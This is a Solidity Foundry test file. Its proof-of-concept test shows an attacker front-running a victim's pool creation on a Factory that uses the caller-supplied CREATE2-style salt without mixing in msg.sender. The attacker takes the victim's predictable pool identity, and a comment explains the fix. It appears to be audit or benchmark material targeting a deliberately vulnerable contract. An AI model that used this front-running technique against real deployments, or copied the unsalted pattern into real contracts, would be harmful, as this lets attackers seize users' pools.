// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import {ERC20} from "solmate/tokens/ERC20.sol";
import {Factory} from "../src/Factory.sol";
import {PrivatePool, PoolDeployer} from "../src/PrivatePool.sol";
import {PrivatePoolMetadata} from "../src/PrivatePoolMetadata.sol";

contract MockToken is ERC20 {
    constructor() ERC20("Mock", "MCK", 18) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract FactorySaltFrontrunTest is Test {
    Factory internal factory;
    MockToken internal token;
    address internal impl;
    address internal victim;
    address internal attacker;
    address internal nftCollection;
    bytes32 internal constant SALT = keccak256("victim-intended-pool");

    function setUp() public {
        victim = vm.addr(0xA11CE);
        attacker = vm.addr(0xBAD);
        nftCollection = vm.addr(0xBEEF);

        factory = new Factory();
        impl = address(new PoolDeployer(address(factory)));
        factory.setPrivatePoolImplementation(impl);
        factory.setPrivatePoolMetadata(address(new PrivatePoolMetadata()));

        token = new MockToken();
    }

    function _create(address who, bytes32 salt) internal returns (PrivatePool pool) {
        uint256[] memory ids = new uint256[](0);
        vm.prank(who);
        pool = factory.create(address(token), nftCollection, 1e18, 1e18, 0, 0, bytes32(0), false, false, salt, ids, 0);
    }

    /// PROOF. The victim broadcasts create(SALT); the attacker front-runs with the SAME salt. Because the
    /// vulnerable Factory feeds the caller-supplied salt straight to the deterministic clone deployer with no
    /// msg.sender entropy, the pool the attacker obtains is the very pool identity the victim chose: the deployed
    /// pool records creationSalt == SALT. The attacker thus owns (via the pool NFT minted in create) the pool for
    /// the victim's predictable salt. A fixed Factory that mixes msg.sender into the salt deploys the attacker's
    /// pool under a different salt, so the recorded creationSalt no longer equals SALT and this assertion fails.
    function test_frontrunCreateHijacksVictimSalt() public {
        PrivatePool attackerPool = _create(attacker, SALT);

        bytes32 recordedSalt = attackerPool.creationSalt();
        assertEq(recordedSalt, SALT, "attacker's pool was deployed under the victim's exact (predictable) salt");
    }

    /// Sanity: create() mints the pool-ownership NFT (id == pool address) to the caller. Holds on both versions.
    function test_createMintsPoolNftToCaller() public {
        PrivatePool pool = _create(victim, keccak256("ordinary-pool"));
        uint256 id = uint256(uint160(address(pool)));
        assertEq(factory.ownerOf(id), victim, "creator owns the pool NFT");
    }
}
